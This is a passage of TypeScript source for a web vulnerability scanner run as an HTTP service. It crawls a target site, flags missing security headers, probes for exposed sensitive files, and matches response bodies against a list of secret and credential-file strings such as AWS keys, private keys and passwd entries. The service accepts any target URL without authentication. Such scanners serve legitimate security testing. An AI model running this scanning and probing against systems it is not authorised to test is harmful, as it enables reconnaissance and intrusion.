    const queue: string[] = [this.config.targetUrl];
    const pages: CrawledPage[] = [];

    while (queue.length > 0 && pages.length < this.config.maxUrls) {
      if (this.cancelled) break;

      const url = queue.shift()!;
      if (visited.has(url)) continue;
      visited.add(url);

      try {
        const response = await this.client.get(url);
        const page = this.parsePage(response, url);
        page.links.forEach(link => {
          if (!visited.has(link) && this.isSameOrigin(link, this.config.targetUrl)) {
            queue.push(link);
          }
        });

        pages.push(page);
        this.emit('crawled', page);
      } catch (error) {
        // Skip failed URLs
      }

      if (this.config.rateLimitMs > 0) {
        await this.sleep(this.config.rateLimitMs);
      }
    }

    return pages;
  }

  /**
   * Cancel running scan
   */
  cancel(): void {
    this.cancelled = true;
    this.emit('cancelled');
  }

  /**
   * Get current scan status
   */
  getStatus(): { isRunning: boolean; findingsCount: number; pagesScanned: number } {
    return {
      isRunning: !this.cancelled,
      findingsCount: this.findings.length,
      pagesScanned: this.crawledPages.length,
    };
  }

  // ==========================================================================
  // PRIVATE METHODS - PARSING
  // ==========================================================================

  private parsePage(response: HttpResponse, url: string): CrawledPage {
    const forms = this.extractForms(response.body, url);
    const links = this.extractLinks(response.body, url);
    const comments = this.extractComments(response.body);
    
    return {
      url,
      statusCode: response.status,
      contentType: response.headers['content-type'] || 'unknown',
      headers: response.headers,
      forms,
      links,
      comments,
      technologies: [],
      timestamp: new Date(),
    };
  }

  private extractForms(html: string, baseUrl: string): FormDefinition[] {
    const forms: FormDefinition[] = [];
    const formRegex = /<form[^>]*>([\s\S]*?)<\/form>/gi;
    let match;

    while ((match = formRegex.exec(html)) !== null) {
      const formHtml = match[1];
      const attrs = this.parseAttributes(match[0]);
      const inputs = this.extractInputs(formHtml);

      forms.push({
        action: attrs.action ? new URL(attrs.action, baseUrl).href : baseUrl,
        method: (attrs.method || 'GET').toUpperCase(),
        inputs,
        enctype: attrs.enctype,
      });
    }

    return forms;
  }

  private extractInputs(html: string): FormInput[] {
    const inputs: FormInput[] = [];
    const inputRegex = /<(input|textarea|select)[^>]*>/gi;
    let match;

    while ((match = inputRegex.exec(html)) !== null) {
      const attrs = this.parseAttributes(match[0]);
      inputs.push({
        name: attrs.name || attrs.id || '',
        type: attrs.type || (match[1].toLowerCase() === 'textarea' ? 'textarea' : 'text'),
        value: attrs.value,
      });
    }

    return inputs;
  }

  private extractLinks(html: string, baseUrl: string): string[] {
    const links: string[] = [];
    const linkRegex = /href=["']([^"']+)["']/gi;
    let match;

    while ((match = linkRegex.exec(html)) !== null) {
      try {
        const href = match[1];
        if (!href.startsWith('#') && !href.startsWith('javascript:') && !href.startsWith('mailto:')) {
          const absoluteUrl = new URL(href, baseUrl).href;
          if (absoluteUrl.startsWith(baseUrl.substring(0, baseUrl.indexOf('/', 8)))) {
            links.push(absoluteUrl);
          }
        }
      } catch (e) {
        // Invalid URL
      }
    }

    return [...new Set(links)];
  }

  private extractComments(html: string): string[] {
    const comments: string[] = [];
    const commentRegex = /<!--([\s\S]*?)-->/g;
    let match;

    while ((match = commentRegex.exec(html)) !== null) {
      comments.push(match[1].trim());
    }

    return comments;
  }

  private parseAttributes(tag: string): Record<string, string> {
    const attrs: Record<string, string> = {};
    const attrRegex = /(\w+)=["']([^"']*)["']/g;
    let match;

    while ((match = attrRegex.exec(tag)) !== null) {
      attrs[match[1]] = match[2];
    }

    return attrs;
  }

  private extractUrlParams(url: string): string[] {
    try {
      const parsedUrl = new URL(url);
      return [...parsedUrl.searchParams.keys()];
    } catch {
      return [];
    }
  }

  private isSameOrigin(url1: string, url2: string): boolean {
    try {
      const u1 = new URL(url1);
      const u2 = new URL(url2);
      return u1.origin === u2.origin;
    } catch {
      return false;
    }
  }

  // ==========================================================================
  // PRIVATE METHODS - DETECTION ENGINES
  // ==========================================================================

  private async detectTechnologies(response: HttpResponse, page: CrawledPage): Promise<void> {
    const content = response.body.toLowerCase();
    const headers = JSON.stringify(response.headers).toLowerCase();

    for (const tech of TECHNOLOGY_FINGERPRINTS) {
      if (tech.pattern.test(content) || tech.pattern.test(headers)) {
        this.discoveredTechnologies.add(tech.name);
      }
    }

    // Server header detection
    const serverHeader = response.headers['server'];
    if (serverHeader) {
      this.discoveredTechnologies.add(`Server: ${serverHeader}`);
    }

    // X-Powered-By detection
    const poweredBy = response.headers['x-powered-by'];
    if (poweredBy) {
      this.discoveredTechnologies.add(poweredBy);
    }

    // Emit detected technologies
    if (this.discoveredTechnologies.size > 0) {
      this.emit('technologies', [...this.discoveredTechnologies]);
    }
  }

  private async analyzeSecurityHeaders(response: HttpResponse): Promise<void> {
    const missingHeaders: typeof SECURITY_HEADERS = [];

    for (const secHeader of SECURITY_HEADERS) {
      const headerValue = response.headers[secHeader.header.toLowerCase()];
      
      if (!headerValue) {
        missingHeaders.push(secHeader);
        
        this.findings.push({
          id: this.generateId(),
          type: 'MISSING_SECURITY_HEADER',
          severity: secHeader.severity,
          confidence: 1.0,
          title: `Missing ${secHeader.shortName} Header`,
          description: `${secHeader.description}. This header is not present in responses.`,
          location: {
            url: this.config.targetUrl,
            method: 'GET',
            header: secHeader.header,
          },
          evidence: {
            request: `GET ${this.config.targetUrl}`,
            response: `Header ${secHeader.header} is missing`,
            payload: '',
          },
          remediation: `Add the following header to all responses:\n${secHeader.header}: <appropriate-value>\n\nSee https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/${secHeader.header} for configuration options.`,
          references: [
            `https://owasp.org/www-project-secure-headers/`,
            `https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/${secHeader.header}`,
          ],
          cwe: 'CWE-693',
          cvssScore: 4.0,
          owaspCategory: 'A05:2021-Security Misconfiguration',
        });
      }
    }

    // Check for information leakage in headers
    const serverHeader = response.headers['server'];
    if (serverHeader && serverHeader.match(/\d+\.\d+/)) {
      this.findings.push({
        id: this.generateId(),
        type: 'SERVER_INFO_LEAKAGE',
        severity: 'LOW',
        confidence: 0.95,
        title: 'Server Version Information Disclosure',
        description: `The server is disclosing its version: ${serverHeader}. This information can help attackers identify known vulnerabilities.`,
        location: { url: this.config.targetUrl, method: 'GET' },
        evidence: {
          request: `GET ${this.config.targetUrl}`,
          response: `Server: ${serverHeader}`,
          payload: '',
        },
        remediation: 'Configure the server to hide or minimize version information in the Server header.',
        references: ['CWE-200'],
        cvssScore: 2.4,
        owaspCategory: 'A09:2021-Security Logging and Monitoring Failures',
      });
    }

    // Check for debug headers
    const debugHeaders = ['X-Debug-Token', 'X-Runtime', 'X-Request-Id'];
    for (const debugHeader of debugHeaders) {
      if (response.headers[debugHeader.toLowerCase()]) {
        this.findings.push({
          id: this.generateId(),
          type: 'INFORMATION_DISCLOSURE',
          severity: 'LOW',
          confidence: 0.8,
          title: 'Debug Header Present',
          description: `Debug header ${debugHeader} is present which may leak implementation details.`,
          location: { url: this.config.targetUrl, method: 'GET' },
          evidence: {
            request: `GET ${this.config.targetUrl}`,
            response: `${debugHeader}: ${response.headers[debugHeader.toLowerCase()]}`,
            payload: '',
          },
          remediation: `Remove ${debugHeader} header from production responses.`,
          references: ['CWE-209'],
          cvssScore: 2.0,
        });
      }
    }
  }

  private async checkInformationDisclosure(): Promise<void> {
    const baseUrl = new URL(this.config.targetUrl);

    for (const disc of DISCLOSURE_PATHS) {
      if (this.cancelled) break;

      try {
        const checkUrl = `${baseUrl.origin}${disc.path}`;
        const response = await this.client.get(checkUrl);

        // Check if file exists (not 404 or redirect)
        if (response.status >= 200 && response.status < 400 && response.status !== 304) {
          // Verify it's actually sensitive content (not just a normal page)
          const isSensitive = this.isSensitiveContent(response.body, disc.path);
          
          if (isSensitive || response.status === 200) {
            this.findings.push({
              id: this.generateId(),
              type: disc.path.includes('.env') || disc.path.includes('.key') || disc.path.includes('password')
                ? 'SENSITIVE_DATA_EXPOSURE'
                : disc.path.includes('.git') || disc.path.includes('.svn')
                ? 'GIT_DISCLOSURE'
                : 'INFORMATION_DISCLOSURE',
              severity: disc.severity as any,
              confidence: isSensitive ? 0.95 : 0.7,
              title: `Sensitive File Exposure: ${disc.name}`,
              description: `Sensitive file or directory "${disc.path}" is accessible publicly.`,
              location: { url: checkUrl, method: 'GET' },
              evidence: {
                request: `GET ${checkUrl}`,
                response: response.body.substring(0, 500),
                payload: '',
              },
              remediation: `Remove or restrict access to ${disc.path}. Configure proper authorization and authentication.`,
              references: ['CWE-538', 'OWASP-A01:2021-Broken Access Control'],
              cvssScore: disc.severity === 'CRITICAL' ? 9.8 : disc.severity === 'HIGH' ? 7.5 : 5.0,
              owaspCategory: 'A01:2021-Broken Access Control',
            });
          }
        }
      } catch (error) {
        // Skip failed requests
      }

      if (this.config.rateLimitMs > 0) {
        await this.sleep(Math.min(this.config.rateLimitMs, 50)); // Faster for disclosure checks
      }
    }
  }

  private isSensitiveContent(body: string, path: string): boolean {
    // Check for common sensitive content patterns using string matching
    const lowerBody = body.toLowerCase();
    const sensitiveStrings = [
      'password', 'passwd', 'api_key', 'apikey', 'secret',
      'private_key', 'privatekey', 'begin private key', 'begin certificate',
      '[client]', 'svn format', 'db_', 'aws_access_key',
      'akia', 'mysql', 'postgres', 'mongodb', 'wp_set_password',
      'root:', 'bin:', 'daemon:', 'shadow'
    ];

    for (const str of sensitiveStrings) {
      if (lowerBody.includes(str)) {
        return true;
      }
    }

    // Specific file checks
    if (path.endsWith('.env')) {
      return /^[A-Z_]+=/m.test(body);
    }
    if (path.includes('passwd') || path.includes('shadow')) {
      return lowerBody.includes('root:') || lowerBody.includes('bin:');
    }

    return false;
  }

  // ==========================================================================
  // UTILITY METHODS
  // ==========================================================================

  private injectPayloadToUrl(url: string, parameter: string, payload: string): string {
    try {
      const parsedUrl = new URL(url);
      
      if (parsedUrl.searchParams.has(parameter)) {
        parsedUrl.searchParams.set(parameter, payload);
      } else {
        parsedUrl.searchParams.append(parameter, payload);
      }
      
      return parsedUrl.toString();
    } catch {
      return `${url}?${parameter}=${payload}`;
    }
  }

  private generateId(): string {
    return `finding_${Date.now()}_${Math.random().toString(36).substring(2, 10)}`;
  }

  private createProgress(phase: string, progress: number, message: string): ScanProgress {
    return {
      phase,
      progress,
      currentUrl: this.config.targetUrl,
      findingsCount: this.findings.length,
      urlsScanned: this.crawledPages.length,
      totalUrls: this.config.maxUrls,
      message,
    };
  }

  private generateSummary(): { critical: number; high: number; medium: number; low: number; info: number } {
    return {
      critical: this.findings.filter(f => f.severity === 'CRITICAL').length,
      high: this.findings.filter(f => f.severity === 'HIGH').length,
      medium: this.findings.filter(f => f.severity === 'MEDIUM').length,
      low: this.findings.filter(f => f.severity === 'LOW').length,
      info: this.findings.filter(f => f.severity === 'INFO').length,
    };
  }

  private sleep(ms: number): Promise<void> {
    return new Promise(resolve => setTimeout(resolve, ms));
  }
}

// ============================================================================
// EXPORTS
// ============================================================================

export default ProfessionalWebScanner;
export { HttpClient };

// ============================================================================
// HTTP SERVER - Microservice Endpoint
// ============================================================================

const SERVER_PORT = parseInt(process.env.PORT || '3010', 10);

const server = Bun.serve({
  port: SERVER_PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    
    // CORS headers
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
    };
    
    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }
    
    // Health check
    if (url.pathname === '/health' && req.method === 'GET') {
      return Response.json({
        status: 'ok',
        service: 'web-scanner',
        version: '1.0.0',
        timestamp: new Date().toISOString(),
        endpoints: ['/health', '/api/execute'],
      }, { headers: corsHeaders });
    }
    
    // Execute endpoint
    if (url.pathname === '/api/execute' && req.method === 'POST') {
      try {
        const body = await req.json();
        const { 
          targetUrl, 
          maxDepth, 
          maxUrls,
          enableSqli,
          enableXss,
          enableSsrf,
          timeout,
          userAgent,
          cookies
        } = body;
        
        if (!targetUrl) {
          return Response.json({ 
            success: false, 
            error: 'Missing required parameter: targetUrl' 
          }, { status: 400, headers: corsHeaders });
        }
        
        const scanner = new ProfessionalWebScanner({
          targetUrl,
          maxDepth,
          maxUrls,
          enableSqli,
          enableXss,
          enableSsrf,
          timeout,
          userAgent,
          cookies,
        });
        
        // Set a timeout for the scan (5 minutes max)
        const scanPromise = scanner.scan();
        const timeoutPromise = new Promise((_, reject) => 
          setTimeout(() => reject(new Error('Scan timeout exceeded (5 minutes)')), 300000)
        );
        
        const result = await Promise.race([scanPromise, timeoutPromise]);
        
        return Response.json({
          success: true,
          data: result,
        }, { headers: corsHeaders });
      } catch (error) {
        return Response.json({ 
          success: false, 
          error: error instanceof Error ? error.message : String(error) 
        }, { status: 500, headers: corsHeaders });
      }
    }
    
    return Response.json({ error: 'Not Found' }, { status: 404, headers: corsHeaders });
  },
});

console.log(`[web-scanner] Service running on port ${SERVER_PORT}`);
export { server };


